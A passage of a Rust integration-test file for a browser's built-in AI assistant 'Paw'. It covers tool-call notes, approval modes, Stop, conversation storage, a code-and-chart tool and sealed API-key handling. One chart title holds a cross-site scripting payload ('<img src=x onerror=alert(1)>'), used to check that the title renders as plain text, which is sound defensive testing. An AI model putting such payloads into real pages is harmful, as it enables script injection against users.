        std::thread::sleep(Duration::from_millis(40));
    }
    assert_eq!(
        *ASSISTANT_COMMENTS.lock().unwrap(),
        vec!["Second kettle.".to_string()]
    );
    let (text, failed) = tool(
        &mut app,
        "navigate",
        serde_json::json!({ "page": page, "url": fx.url("/assistant/shop") }),
    );
    assert!(!failed, "{text}");
    let (text, failed) = tool(
        &mut app,
        "type",
        serde_json::json!({ "page": page, "selector": "#pw", "text": "hunter2" }),
    );
    assert!(
        failed && text.contains("never types into a password field"),
        "{text}"
    );

    // Back to "Ask First": a question left waiting is withdrawn (a no) when the panel closes.
    approvals(&mut app, "ask");
    tool(
        &mut app,
        "type",
        serde_json::json!({ "page": page, "selector": "textarea", "text": "Third." }),
    );
    start(
        &mut app,
        "click",
        serde_json::json!({ "page": page, "selector": "form button" }),
    );
    question(&mut app).expect("asked");
    app.call(Command::Click {
        control: "assistant".into(),
    });
    std::thread::sleep(Duration::from_millis(300));
    app.call(Command::Click {
        control: "assistant".into(),
    });
    app.until("the panel's page is ready again", |s| {
        s["windows"][0]["assistant"]["ready"] == true
    });
    std::thread::sleep(Duration::from_millis(300));
    assert_eq!(
        ASSISTANT_COMMENTS.lock().unwrap().len(),
        1,
        "the withdrawn post didn't go"
    );
    assert_eq!(paw_title(&mut app), "Kettle shop");
    // Back in Ask mode: not acting.
    let (text, failed) = tool(&mut app, "read", serde_json::json!({ "page": page }));
    assert!(failed && text.contains("Ask mode"), "{text}");
    app.quit();

    // (All of that with agent control off: Paw needs no socket.) With it on, no outside agent can take Paw's name.
    let mut app = App::launch(&["--control", &fx.url("/page?title=Start")]);
    app.wait(None, "finished", 0);
    let socket = pw_mcp::client::socket_from_profile(app.profile()).unwrap();
    let mut outside = pw_mcp::client::Client::new(socket, "paw");
    let refused = outside.call_raw("page.list", serde_json::json!({}));
    assert!(
        refused
            .as_ref()
            .is_err_and(|e| e.message.contains("browser's own assistant")),
        "{refused:?}"
    );
    app.quit();
}

/// IT-362: what the user sees while Paw acts. Each browser tool call is a line in the chat in the user's words
/// ("Opening 127.0.0.1…", then "Opening 127.0.0.1"); the mode can't change while Paw is at work; a question waits in
/// the chat, and Stop withdraws it as a no: the step doesn't happen.
#[test]
#[ignore]
fn it362_assistant_shows_what_it_does() {
    use serde_json::json;
    let fx = Fixtures::start();
    let ask = |app: &mut App, js: &str| -> String {
        app.call(Command::AssistantCall { js: js.into() })
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    let toggle = |app: &mut App| {
        app.call(Command::Click {
            control: "assistant".into(),
        });
    };
    let ready = |app: &mut App| {
        app.until("the panel's page is ready", |s| {
            s["windows"][0]["assistant"]["ready"] == true
        });
    };
    let shop = fx.url("/assistant/shop");
    let mut app = App::launch_env(
        &[&fx.url("/page?title=Start")],
        &[("PUROWSER_ASSISTANT", "1")],
    );
    app.wait(None, "finished", 0);
    // Paw's tab for the shop, to know its page id for the script.
    toggle(&mut app);
    ready(&mut app);
    ask(
        &mut app,
        "document.querySelector('.modes [data-mode=agent]').click(); return 'set';",
    );
    std::thread::sleep(Duration::from_millis(150));
    let opened = ask(
        &mut app,
        &format!(
            "const r = await (await fetch('tool/browser', {{ method: 'POST', body: JSON.stringify({{ name: 'open_page', arguments: {{ url: {shop:?} }} }}) }})).json(); return r.content[0].text;"
        ),
    );
    let page = opened
        .split(|c: char| c.is_whitespace() || c == '(' || c == ')' || c == ',' || c == ':')
        .find(|w| {
            w.starts_with('p')
                && w.contains('.')
                && w[1..].chars().all(|c| c.is_ascii_digit() || c == '.')
        })
        .unwrap_or_else(|| panic!("no page id in {opened}"))
        .to_string();
    toggle(&mut app);
    let script = json!({ "tokens_per_second": 2000, "responses": [
        { "blocks": [{ "tool": "open_page", "args": { "url": shop } }], "stop": "toolUse" },
        { "blocks": [{ "text": "It is open." }] },
        { "blocks": [{ "tool": "click", "args": { "page": page, "selector": "form button" } }], "stop": "toolUse" },
        { "blocks": [{ "text": "Stopped before posting." }] },
    ] });
    app.call(Command::AssistantScript { script });
    toggle(&mut app);
    ready(&mut app);
    ask(
        &mut app,
        "document.querySelector('.modes [data-mode=agent]').click(); return 'set';",
    );
    std::thread::sleep(Duration::from_millis(150));
    let say = |text: &str| {
        format!(
            "const input = document.querySelector('.compose textarea'); input.value = '{text}'; input.dispatchEvent(new Event('input')); \
             document.querySelector('.compose .send').click(); return 'asked';"
        )
    };
    let state = "return JSON.stringify({ notes: [...document.querySelectorAll('.talk .note')].map((n) => n.textContent), \
         answers: [...document.querySelectorAll('.talk .answer')].map((n) => n.textContent), asks: document.querySelectorAll('.talk > .ask').length, \
         running: document.querySelector('.compose .send').dataset.state === 'stop', modesOff: [...document.querySelectorAll('.modes button')].every((b) => b.disabled) });";
    let until = |app: &mut App, what: &str, check: &dyn Fn(&Value) -> bool| -> Value {
        let mut last = Value::Null;
        for _ in 0..200 {
            last = serde_json::from_str(&ask(app, state)).unwrap();
            if check(&last) {
                return last;
            }
            std::thread::sleep(Duration::from_millis(40));
        }
        panic!("{what}: {last}");
    };

    ask(&mut app, &say("Open the shop."));
    let first = until(&mut app, "the first answer", &|v| {
        v["answers"].as_array().is_some_and(|a| a.len() == 1) && v["running"] == false
    });
    let notes: Vec<String> = serde_json::from_value(first["notes"].clone()).unwrap();
    assert_eq!(notes[0], "Opening 127.0.0.1", "{first}");
    // How long it took, after the answer.
    assert!(
        notes.len() == 2 && notes[1].starts_with("Took ") && notes[1].ends_with(" s"),
        "{first}"
    );
    assert_eq!(first["answers"], json!(["It is open."]));
    // The tab Paw left open sleeps once it has answered (its next call wakes it).
    let paws = |app: &mut App| -> Vec<Value> {
        app.state()["windows"][0]["tabs"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|t| t["owner"] == "agent:paw")
            .cloned()
            .collect()
    };
    app.until("Paw's tab asleep", |s| {
        s["windows"][0]["tabs"]
            .as_array()
            .unwrap()
            .iter()
            .any(|t| t["owner"] == "agent:paw" && t["live"] == false)
    });
    assert_eq!(paws(&mut app).len(), 1, "kept, asleep");

    // A step that waits for the user, while Paw is at work: the modes are off, the question is in the chat.
    ask(&mut app, &say("Post an empty comment."));
    let waiting = until(&mut app, "the question", &|v| v["asks"] == 1);
    assert_eq!(
        (waiting["running"].clone(), waiting["modesOff"].clone()),
        (json!(true), json!(true)),
        "{waiting}"
    );
    // Stop: the question is withdrawn as a no, and the step doesn't happen.
    ask(
        &mut app,
        "document.querySelector('.compose .send').click(); return 'stopped';",
    );
    let stopped = until(&mut app, "stopped", &|v| {
        v["running"] == false && v["asks"] == 0
    });
    let notes: Vec<String> = serde_json::from_value(stopped["notes"].clone()).unwrap();
    assert!(
        notes.contains(&"Refused: Click “Post”".to_string()),
        "{stopped}"
    );
    assert!(notes.contains(&"Stopped.".to_string()), "{stopped}");
    std::thread::sleep(Duration::from_millis(400));
    let s = app.state();
    let tab = s["windows"][0]["tabs"]
        .as_array()
        .unwrap()
        .iter()
        .find(|t| t["owner"] == "agent:paw")
        .cloned()
        .unwrap();
    assert_eq!(
        tab["title"], "Kettle shop",
        "the withdrawn step didn't happen: {tab}"
    );
    app.quit();
}

/// IT-363: a trackpad pinch doesn't magnify a page: in, out, hard or ending on a big step, the page keeps its size
/// and never scrolls sideways (with Paw open too). Zoom In and Zoom Out size a page. Pinches are sent as the trackpad
/// sends them (magnify events, began → changed → ended).
#[test]
#[ignore]
fn it363_pinch_does_not_magnify() {
    let fx = Fixtures::start();
    let mut app = App::launch(&[&fx.url("/tall")]);
    app.wait(None, "finished", 0);
    let magnification = |app: &mut App| {
        app.state()["windows"][0]["page_view"]["magnification"]
            .as_f64()
            .unwrap()
    };
    let page = |app: &mut App| -> Value {
        let v = app.call(Command::Eval {
            tab: None,
            js: "JSON.stringify({ x: scrollX, scale: visualViewport.scale, wider: document.documentElement.scrollWidth > innerWidth })".into(),
        });
        serde_json::from_str(v.as_str().unwrap()).unwrap()
    };
    // Sends a pinch and samples the magnification while it runs and after: every reading seen.
    let pinch = |app: &mut App, steps: Vec<f64>| -> (f64, f64) {
        let n = steps.len();
        let read = app.call(Command::Pinch { steps });
        assert!(
            read.as_array().unwrap().iter().all(|e| e["type"] == 30),
            "magnify events: {read}"
        );
        let (mut lowest, mut highest) = (f64::MAX, f64::MIN);
        let end = Instant::now() + Duration::from_millis(30 * n as u64 + 900);
        while Instant::now() < end {
            let m = magnification(app);
            lowest = lowest.min(m);
            highest = highest.max(m);
            std::thread::sleep(Duration::from_millis(15));
        }
        (lowest, highest)
    };
    let unmoved = |app: &mut App, what: &str| {
        let p = page(app);
        assert_eq!(
            (p["x"].clone(), p["scale"].clone(), p["wider"].clone()),
            (
                serde_json::json!(0),
                serde_json::json!(1),
                serde_json::json!(false)
            ),
            "{what}: {p}"
        );
    };
    let cases: [(&str, Vec<f64>); 4] = [
        ("in", vec![0.0, 0.12, 0.12, 0.12, 0.12, 0.0]),
        ("out", vec![0.0, -0.15, -0.15, -0.15, 0.0]),
        (
            "in, then out hard, ending on a big step",
            vec![0.0, 0.15, 0.15, 0.15, -0.3, -0.45],
        ),
        ("out, then in", vec![-0.001, -0.05, 0.15, 0.15, 0.15, 0.0]),
    ];
    for (what, steps) in cases.clone() {
        assert_eq!(pinch(&mut app, steps), (1.0, 1.0), "{what}");
        unmoved(&mut app, what);
    }
    // With Paw open (the page area narrower) too.
    app.call(Command::Click {
        control: "assistant".into(),
    });
    app.until("the panel's page is ready", |s| {
        s["windows"][0]["assistant"]["ready"] == true
    });
    for (what, steps) in cases {
        assert_eq!(pinch(&mut app, steps), (1.0, 1.0), "with Paw open, {what}");
        unmoved(&mut app, what);
    }
    app.quit();
}

/// IT-364: the chat never scrolls sideways: a long address, a long word, a wide code
/// block in an answer, a long question. Words wrap; a code block scrolls within itself.
#[test]
#[ignore]
fn it364_assistant_chat_never_scrolls_sideways() {
    use serde_json::json;
    let fx = Fixtures::start();
    let long = format!("https://example.com/{}", "segment-".repeat(40));
    let word = "Supercalifragilistic".repeat(12);
    let code = format!("```\n{}\n```", "let x = 1; ".repeat(40));
    let answer = format!("See {long} and {word}.\n\n{code}");
    let script =
        json!({ "tokens_per_second": 4000, "responses": [{ "blocks": [{ "text": answer }] }] });
    let mut app = App::launch(&[&fx.url("/page?title=Wide")]);
    app.wait(None, "finished", 0);
    app.call(Command::AssistantScript { script });
    app.call(Command::Click {
        control: "assistant".into(),
    });
    app.until("the panel's page is ready", |s| {
        s["windows"][0]["assistant"]["ready"] == true
    });
    let question =
        "Tell me about ".to_string() + &"averyveryverylongwordwithoutanybreaks".repeat(6);
    let ask = |app: &mut App, js: &str| -> String {
        app.call(Command::AssistantCall { js: js.into() })
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    ask(
        &mut app,
        &format!(
            "const input = document.querySelector('.compose textarea'); input.value = {question:?}; input.dispatchEvent(new Event('input')); \
         document.querySelector('.compose .send').click(); return 'asked';"
        ),
    );
    let mut v = Value::Null;
    for _ in 0..200 {
        let got = ask(
            &mut app,
            "const t = document.querySelector('.talk'), pre = document.querySelector('.talk .answer pre'); \
             const done = document.querySelector('.compose .send').dataset.state === 'send' && !!pre; \
             return JSON.stringify({ done, talk: [t.scrollWidth, t.clientWidth], pre: pre ? [pre.scrollWidth > pre.clientWidth, pre.getBoundingClientRect().right <= t.getBoundingClientRect().right + 1] : null });",
        );
        v = serde_json::from_str(&got).unwrap();
        if v["done"] == true {
            break;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    let talk = ask(
        &mut app,
        "return document.querySelector('.talk').innerText.slice(0, 600);",
    );
    assert_eq!(v["done"], true, "{v} {talk}");
    assert_eq!(v["talk"][0], v["talk"][1], "no sideways scroll: {v}");
    assert_eq!(
        v["pre"],
        json!([true, true]),
        "the code block scrolls within itself: {v}"
    );
    app.quit();
}

/// IT-365: Paw's conversations are kept: closing the panel, or the browser, loses none. On an empty
/// conversation the latest are listed; the list button shows them all; one opens again where it was, and the next
/// question goes on from it; "+" starts a new one. They live in the profile, pictures left out.
#[test]
#[ignore]
fn it365_assistant_conversations_are_kept() {
    use serde_json::json;
    let fx = Fixtures::start();
    let ask = |app: &mut App, js: &str| -> String {
        app.call(Command::AssistantCall { js: js.into() })
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    let toggle = |app: &mut App| {
        app.call(Command::Click {
            control: "assistant".into(),
        });
    };
    let ready = |app: &mut App| {
        app.until("the panel's page is ready", |s| {
            s["windows"][0]["assistant"]["ready"] == true
        });
    };
    let say = |app: &mut App, text: &str, answers: usize| {
        ask(
            app,
            &format!(
                "const input = document.querySelector('.compose textarea'); input.value = {text:?}; input.dispatchEvent(new Event('input')); document.querySelector('.compose .send').click(); return 'asked';"
            ),
        );
        for _ in 0..200 {
            let n = ask(
                app,
                "return document.querySelector('.compose .send').dataset.state === 'send' ? String(document.querySelectorAll('.talk .answer').length) : '-';",
            );
            if n == answers.to_string() {
                // Kept right after the turn: give the write a moment.
                std::thread::sleep(Duration::from_millis(300));
                return;
            }
            std::thread::sleep(Duration::from_millis(40));
        }
        panic!("no answer to {text}");
    };
    let script = json!({ "tokens_per_second": 4000, "responses": [
        { "blocks": [{ "text": "Kettles boil water." }] },
        { "blocks": [{ "text": "Teapots steep tea." }] },
        { "blocks": [{ "text": "Still about kettles." }] },
    ] });
    let mut app = App::launch(&[&fx.url("/page?title=Kitchen")]);
    app.wait(None, "finished", 0);
    app.call(Command::AssistantScript {
        script: script.clone(),
    });
    toggle(&mut app);
    ready(&mut app);
    assert_eq!(
        ask(
            &mut app,
            "return String(document.querySelectorAll('.empty .recent .chat').length);"
        ),
        "0",
        "none yet"
    );
    say(&mut app, "What are kettles for?", 1);
    // A new conversation, its own question.
    ask(
        &mut app,
        "document.querySelector('.head [aria-label=\"New Chat\"]').click(); return 'new';",
    );
    std::thread::sleep(Duration::from_millis(300));
    assert_eq!(
        ask(
            &mut app,
            "return String(document.querySelectorAll('.talk .answer').length);"
        ),
        "0",
        "a fresh conversation"
    );
    say(&mut app, "And teapots?", 1);
    let profile = app.profile().to_path_buf();
    let kept = |dir: &std::path::Path| -> usize {
        std::fs::read_dir(dir.join("assistant/sessions"))
            .map(|d| d.count())
            .unwrap_or(0)
    };
    assert_eq!(kept(&profile), 2, "both kept in the profile");
    // Closed and opened again: the latest are listed on the empty conversation, newest first.
    toggle(&mut app);
    std::thread::sleep(Duration::from_millis(300));
    toggle(&mut app);
    ready(&mut app);
    let mut recent = String::new();
    for _ in 0..50 {
        recent = ask(
            &mut app,
            "return [...document.querySelectorAll('.empty .recent .chat .title')].map((t) => t.textContent).join('|');",
        );
        if !recent.is_empty() {
            break;
        }
        std::thread::sleep(Duration::from_millis(40));
    }
    assert_eq!(recent, "And teapots?|What are kettles for?");
    let profile_dir = app.quit_keep_profile();

    // Another launch: still there. The list button shows them; one opens where it was, and goes on.
    let mut app = App::launch_env_in(profile_dir, &[&fx.url("/page?title=Kitchen")], &[]);
    app.wait(None, "finished", 0);
    app.call(Command::AssistantScript { script: json!({ "tokens_per_second": 4000, "responses": [{ "blocks": [{ "text": "Still about kettles." }] }] }) });
    toggle(&mut app);
    ready(&mut app);
    ask(
        &mut app,
        "document.querySelector('.head [aria-label=\"Chats\"]').click(); return 'list';",
    );
    let mut listed = String::new();
    for _ in 0..50 {
        listed = ask(
            &mut app,
            "const v = document.querySelector('.chats'); return v.hidden ? '' : [...v.querySelectorAll('.chat .title')].map((t) => t.textContent).join('|');",
        );
        if !listed.is_empty() {
            break;
        }
        std::thread::sleep(Duration::from_millis(40));
    }
    assert_eq!(listed, "And teapots?|What are kettles for?");
    if let Ok(path) = std::env::var("PW_SHOT") {
        app.call(Command::Screenshot { path });
    }
    ask(
        &mut app,
        "[...document.querySelectorAll('.chats .chat')].find((c) => c.textContent.includes('kettles')).click(); return 'open';",
    );
    let mut drawn = String::new();
    for _ in 0..50 {
        drawn = ask(
            &mut app,
            "return [...document.querySelectorAll('.talk .asked, .talk .answer')].map((n) => n.textContent).join('|');",
        );
        if !drawn.is_empty() {
            break;
        }
        std::thread::sleep(Duration::from_millis(40));
    }
    assert_eq!(
        drawn, "What are kettles for?|Kettles boil water.",
        "opened where it was"
    );
    say(&mut app, "Tell me more.", 2);
    let sent = ask(
        &mut app,
        "return JSON.stringify(window.pwAssistant.transcript().length > 0 && JSON.parse(window.pwAssistant.transcript()).filter((m) => m.role === 'user').map((m) => m.text));",
    );
    assert_eq!(
        sent, r#"["What are kettles for?","Tell me more."]"#,
        "the conversation went on from where it was"
    );
    assert_eq!(kept(app.profile()), 2, "the same conversation, kept again");

    // Deleted from the list: its button asks once in place, a second press deletes it for good. Deleting the one
    // open starts a new conversation.
    ask(
        &mut app,
        "document.querySelector('.icon.list').click(); for (let i = 0; i < 40 && document.querySelector('.chats').hidden; i++) await new Promise((r) => setTimeout(r, 25)); await new Promise((r) => setTimeout(r, 200)); return 'list';",
    );
    let delete = |app: &mut App, words: &str, presses: usize| -> String {
        ask(
            app,
            &format!(
                "const row = [...document.querySelectorAll('.chats .chat-row')].find((r) => r.textContent.includes('{words}')); \
                 const del = row.querySelector('.delete'); const was = del.textContent.trim(); \
                 for (let i = 0; i < {presses}; i++) {{ del.click(); await new Promise((r) => setTimeout(r, 20)); }} \
                 for (let i = 0; i < 40; i++) await new Promise((r) => setTimeout(r, 25)); \
                 return JSON.stringify({{ was, now: del.isConnected ? del.textContent.trim() : null, \
                   rows: [...document.querySelectorAll('.chats .chat-row .title')].map((t) => t.textContent) }});"
            ),
        )
    };
    let asked: Value = serde_json::from_str(&delete(&mut app, "teapots", 1)).unwrap();
    assert_eq!(asked["now"], "Delete", "it asks first: {asked}");
    assert_eq!(kept(app.profile()), 2, "nothing deleted on the first press");
    let gone: Value = serde_json::from_str(&delete(&mut app, "teapots", 2)).unwrap();
    assert_eq!(gone["rows"], json!(["What are kettles for?"]), "{gone}");
    assert_eq!(kept(app.profile()), 1, "deleted from the profile");
    // The open one: a new, empty conversation after it.
    let gone: Value = serde_json::from_str(&delete(&mut app, "kettles", 2)).unwrap();
    assert_eq!(gone["rows"], json!([]), "{gone}");
    assert_eq!(kept(app.profile()), 0);
    let fresh = ask(
        &mut app,
        "return String(document.querySelectorAll('.talk .asked').length);",
    );
    assert_eq!(fresh, "0", "a new conversation");
    app.quit();
}

/// IT-366: code mode and charts in Paw. `run_code` runs model-written JavaScript in a QuickJS VM
/// (WebAssembly, in the panel's page, no worker): it calls Paw's other tools (`tools.read_page()`, `tools.draw_chart()`)
/// and only its output goes back to the model. `draw_chart` draws an SVG chart in the chat from data; words the model
/// gives are text, never markup. A script that computes forever is stopped; one that fails says why.
#[test]
#[ignore]
fn it366_assistant_runs_code_and_draws_charts() {
    use serde_json::json;
    let fx = Fixtures::start();
    let code = "const page = await tools.read_page({}); const words = String(page).split(/\\s+/).filter(Boolean).length; \
        text('words ' + words); \
        await tools.draw_chart({ type: 'bar', title: 'Kettles <img src=x onerror=alert(1)>', labels: ['K-1', 'K-2', 'K-3'], series: [{ name: 'sold', values: [3, 5, 2] }] }); \
        return words * 2;";
    let script = json!({ "tokens_per_second": 4000, "responses": [
        { "blocks": [{ "tool": "run_code", "args": { "code": code } }], "stop": "toolUse" },
        { "blocks": [{ "text": "Counted and drew it." }] },
        { "blocks": [{ "tool": "run_code", "args": { "code": "while (true) {}" } }], "stop": "toolUse" },
        { "blocks": [{ "text": "That one ran too long." }] },
        { "blocks": [{ "tool": "draw_chart", "args": { "type": "line", "labels": [1, 2, 3, 4], "series": [{ "name": "a", "values": [1, 4, 2, 5] }, { "name": "b", "values": [2, 2, 3, 1] }] } }], "stop": "toolUse" },
        { "blocks": [{ "text": "A line chart." }] },
        { "blocks": [{ "tool": "draw_chart", "args": { "type": "calendar", "title": "Posts by day",
            "labels": ["2026-11-02", "2026-11-03", "2026-11-04", "2026-11-05", "2026-11-06", "2026-11-07", "2026-11-08", "2026-11-09", "2026-11-10"],
            "series": [{ "values": [0, 2, null, 5, 1, null, 0, 3, 4] }] } }], "stop": "toolUse" },
        { "blocks": [{ "text": "Your days." }] },
    ] });
    let mut app = App::launch(&[&fx.url("/page?title=Kettle-shop")]);
    app.wait(None, "finished", 0);
    app.call(Command::AssistantScript { script });
    app.call(Command::Click {
        control: "assistant".into(),
    });
    app.until("the panel's page is ready", |s| {
        s["windows"][0]["assistant"]["ready"] == true
    });
    let ask = |app: &mut App, js: &str| -> String {
        app.call(Command::AssistantCall { js: js.into() })
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    ask(
        &mut app,
        "const c = document.querySelector('.empty .permit [data-choice=always]'); if (c) c.click(); return 'ok';",
    );
    // `text` empty: only waits for the turn already asked.
    let say = |app: &mut App, text: &str, answers: usize| -> Value {
        if !text.is_empty() {
            ask(
                app,
                &format!(
                    "const input = document.querySelector('.compose textarea'); input.value = {text:?}; input.dispatchEvent(new Event('input')); document.querySelector('.compose .send').click(); return 'asked';"
                ),
            );
        }
        let started = Instant::now();
        let mut v = Value::Null;
        while started.elapsed() < Duration::from_secs(30) {
            v = serde_json::from_str(&ask(app, "return JSON.stringify({ done: document.querySelector('.compose .send').dataset.state === 'send', \
                answers: [...document.querySelectorAll('.talk .answer')].map((n) => n.textContent), \
                notes: [...document.querySelectorAll('.talk .note:not(.took)')].map((n) => n.textContent), \
                charts: [...document.querySelectorAll('.talk .chart')].map((c) => ({ caption: (c.querySelector('figcaption') || {}).textContent || '', bars: c.querySelectorAll('rect.bar').length, lines: c.querySelectorAll('polyline').length, images: c.querySelectorAll('img').length })) });")).unwrap();
            if v["done"] == true && v["answers"].as_array().is_some_and(|a| a.len() == answers) {
                v["seconds"] = json!(started.elapsed().as_secs_f64());
                return v;
            }
            std::thread::sleep(Duration::from_millis(50));
        }
        panic!("no answer to {text}: {v}");
    };

    // A script that reads the page through Paw's tool, prints, draws, and returns.
    let first = say(&mut app, "Count the words and chart some numbers.", 1);
    assert_eq!(
        first["notes"],
        json!(["Ran code · 2 tool calls"]),
        "{first}"
    );
    assert_eq!(
        first["charts"],
        json!([{ "caption": "Kettles <img src=x onerror=alert(1)>", "bars": 3, "lines": 0, "images": 0 }]),
        "{first}"
    );
    let transcript: Value =
        serde_json::from_str(&ask(&mut app, "return window.pwAssistant.transcript();")).unwrap();
    let result = transcript
        .as_array()
        .unwrap()
        .iter()
        .find(|m| m["tool"] == "run_code")
        .map(|m| m["text"].as_str().unwrap_or_default().to_string())
        .unwrap_or_default();
    assert!(
        result.starts_with("words ") && result.contains("Returned: "),
        "only the output goes back: {result}"
    );
    eprintln!(
        "it366: first script (QuickJS compiled and run) in {:.2} s",
        first["seconds"].as_f64().unwrap()
    );

    assert_eq!(
        ask(
            &mut app,
            "return (document.querySelector('.talk .note[data-where]') || {dataset: {}}).dataset.where || '';"
        ),
        "worker",
        "the script ran in a worker"
    );
    // A script that computes forever is stopped, and says so; the panel stays free meanwhile (the worker computes).
    ask(
        &mut app,
        "const input = document.querySelector('.compose textarea'); input.value = 'Loop.'; input.dispatchEvent(new Event('input')); document.querySelector('.compose .send').click(); return 'asked';",
    );
    std::thread::sleep(Duration::from_millis(1200));
    let probe = Instant::now();
    let busy = ask(
        &mut app,
        "return document.querySelector('.compose .send').dataset.state;",
    );
    assert_eq!(busy, "stop", "still running the loop");
    assert!(
        probe.elapsed() < Duration::from_millis(500),
        "the panel answered at once: {:?}",
        probe.elapsed()
    );
    let second = say(&mut app, "", 2);
    let notes = second["notes"].as_array().unwrap();
    assert_eq!(notes.last().unwrap(), "The code didn't finish", "{second}");
    let transcript: Value =
        serde_json::from_str(&ask(&mut app, "return window.pwAssistant.transcript();")).unwrap();
    let failed = transcript
        .as_array()
        .unwrap()
        .iter()
        .filter(|m| m["tool"] == "run_code")
        .nth(1)
        .cloned()
        .unwrap();
    assert!(
        failed["error"] == true && failed["text"].as_str().unwrap().contains("timeout"),
        "{failed}"
    );
    assert!(second["seconds"].as_f64().unwrap() < 20.0, "{second}");

    // A chart called directly: two lines.
    let third = say(&mut app, "Plot a and b.", 3);
    if let Ok(path) = std::env::var("PW_SHOT") {
        app.call(Command::Screenshot { path });
    }
    if let Ok(path) = std::env::var("PW_SHOT") {
        app.call(Command::Screenshot { path });
    }
    assert_eq!(third["charts"][1]["lines"], 2, "{third}");
    assert_eq!(
        third["notes"].as_array().unwrap().last().unwrap(),
        "Drew a chart"
    );
    // A calendar: a cell a day; a day with no data outlined, apart from a day with none.
    say(&mut app, "Show my days.", 4);
    let days = ask(
        &mut app,
        "const c = [...document.querySelectorAll('.talk .chart')].pop(); return JSON.stringify({ caption: c.querySelector('figcaption').textContent, \
         days: c.querySelectorAll('rect.day:not([width=\"9\"])').length, unknown: c.querySelectorAll('rect.day.unknown:not([width=\"9\"])').length, \
         zero: c.querySelectorAll('rect.day.level0:not([width=\"9\"])').length, top: c.querySelectorAll('rect.day.level4:not([width=\"9\"])').length });",
    );
    assert_eq!(
        days,
        r#"{"caption":"Posts by day","days":9,"unknown":2,"zero":2,"top":2}"#
    );
    if let Ok(path) = std::env::var("PW_SHOT_CALENDAR") {
        app.call(Command::Screenshot { path });
    }
    // Paw's own tools are in the browser's journal, as Paw's: the code that ran, the one that didn't (its message
    // only as a length), the chart.
    let profile = app.quit_keep_profile();
    let rows = std::process::Command::new("sqlite3")
        .arg(profile.path().join("journal.db"))
        .arg("select kind || ' ' || data from entries where agent = 'paw' order by seq")
        .output()
        .expect("sqlite3");
    let rows = String::from_utf8_lossy(&rows.stdout).to_string();
    let lines: Vec<&str> = rows.lines().collect();
    assert_eq!(lines.len(), 4, "{rows}");
    assert!(
        lines[0].starts_with("assistant.tool {") && lines[0].contains(r#""tool":"run_code""#),
        "{rows}"
    );
    assert!(
        lines[1].starts_with("assistant.tool_failed {")
            && lines[1].contains(r#""error":"timeout""#)
            && lines[1].contains("[redacted"),
        "{rows}"
    );
    assert!(lines[2].contains(r#""tool":"draw_chart""#), "{rows}");
}

/// IT-367: Paw with an OpenRouter key. The key is typed in the browser's bar (never in the panel's page), kept
/// sealed in the profile, and put on requests by the browser: the page has a stand-in, the provider gets the key.
/// It is there after a relaunch without asking again; forgetting it takes the model away and the file with it.
#[test]
#[ignore]
fn it367_assistant_openrouter_key() {
    let fx = Fixtures::start();
    let key = "sk-or-v1-CANARY-367-key";
    let ask = |app: &mut App, js: &str| -> String {
        app.call(Command::AssistantCall { js: js.into() })
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    let env = [(
        "PUROWSER_ASSISTANT_UPSTREAM",
        fx.url("/assistant/openrouter"),
    )];
    let env: Vec<(&str, &str)> = env.iter().map(|(k, v)| (*k, v.as_str())).collect();
    let mut app = App::launch_env(&[&fx.url("/page?title=Shop")], &env);
    app.wait(None, "finished", 0);
    app.call(Command::Click {
        control: "assistant".into(),
    });
    app.until("the panel's page is ready", |s| {
        s["windows"][0]["assistant"]["ready"] == true
    });
    let composer = |app: &mut App| {
        ask(
            app,
            "return document.querySelector('.compose textarea').disabled ? 'off' : 'on';",
        )
    };
    assert_eq!(composer(&mut app), "off", "no model yet");
    // The key button: the bar above the page asks for it.
    ask(
        &mut app,
        "document.querySelector('.compose .setup .key').click(); return 'pressed';",
    );
    app.until("the bar asks for the key", |s| {
        s["windows"][0]["agent_bar"]
            .as_str()
            .is_some_and(|t| t.contains("OpenRouter key"))
    });
    assert_eq!(
        ask(
            &mut app,
            "return document.querySelector('.compose .setup .hint').textContent;"
        ),
        "Type the key in the bar above the page."
    );
    app.call(Command::SetAgentSecret { text: key.into() });
    app.call(Command::Click {
        control: "agent_bar".into(),
    });
    let mut on = String::new();
    for _ in 0..100 {
        on = composer(&mut app);
        if on == "on" {
            break;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    assert_eq!(on, "on", "the key gives Paw a model");
    let pickers = ask(
        &mut app,
        "return [...document.querySelectorAll('.compose .account select')].map((s) => s.value).join('|') + '|' + document.querySelector('.compose .account .out').textContent;",
    );
    assert!(
        pickers.starts_with("openrouter|openai/gpt-6.1-terra|medium|"),
        "{pickers}"
    );
    assert!(pickers.ends_with("|Forget the Key"), "{pickers}");
    if let Ok(path) = std::env::var("PW_SHOT") {
        app.call(Command::Screenshot { path });
    }
    // The page never has the key: not in what it shows, not in what the browser told it.
    let page = ask(
        &mut app,
        "return document.documentElement.outerHTML + JSON.stringify(performance.getEntries().map((e) => e.name));",
    );
    assert!(!page.contains("CANARY"), "the key reached the page");

    let before = pw_stress::fixtures::assistant_seen().len();
    ask(
        &mut app,
        "const input = document.querySelector('.compose textarea'); input.value = 'What does this page sell?'; input.dispatchEvent(new Event('input')); document.querySelector('.compose .send').click(); return 'asked';",
    );
    let mut answer = String::new();
    for _ in 0..200 {
        answer = ask(
            &mut app,
            "return document.querySelector('.compose .send').dataset.state === 'send' ? (document.querySelector('.talk .answer') || document.querySelector('.talk .note') || {}).textContent || '' : '';",
        );
        if !answer.is_empty() {
            break;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    assert_eq!(answer, pw_stress::fixtures::ASSISTANT_ANSWER);
    let seen = pw_stress::fixtures::assistant_seen();
    let got = &seen[before..];
    assert_eq!(got.len(), 1, "{got:?}");
    assert_eq!(
        got[0].authorization,
        format!("Bearer {key}"),
        "the provider gets the key"
    );
    assert_eq!(got[0].model, "openai/gpt-6.1-terra");
    assert_eq!(got[0].effort, "medium");
    let profile = app.profile().to_path_buf();
    let kept = std::fs::read_to_string(profile.join("assistant-keys.json")).expect("kept");
    assert!(!kept.contains("CANARY"), "kept sealed: {kept}");
    let profile_dir = app.quit_keep_profile();

    // Another launch: the key is there, nothing asked.
    let mut app = App::launch_env_in(profile_dir, &[&fx.url("/page?title=Shop")], &env);
    app.wait(None, "finished", 0);
    app.call(Command::Click {
        control: "assistant".into(),
    });
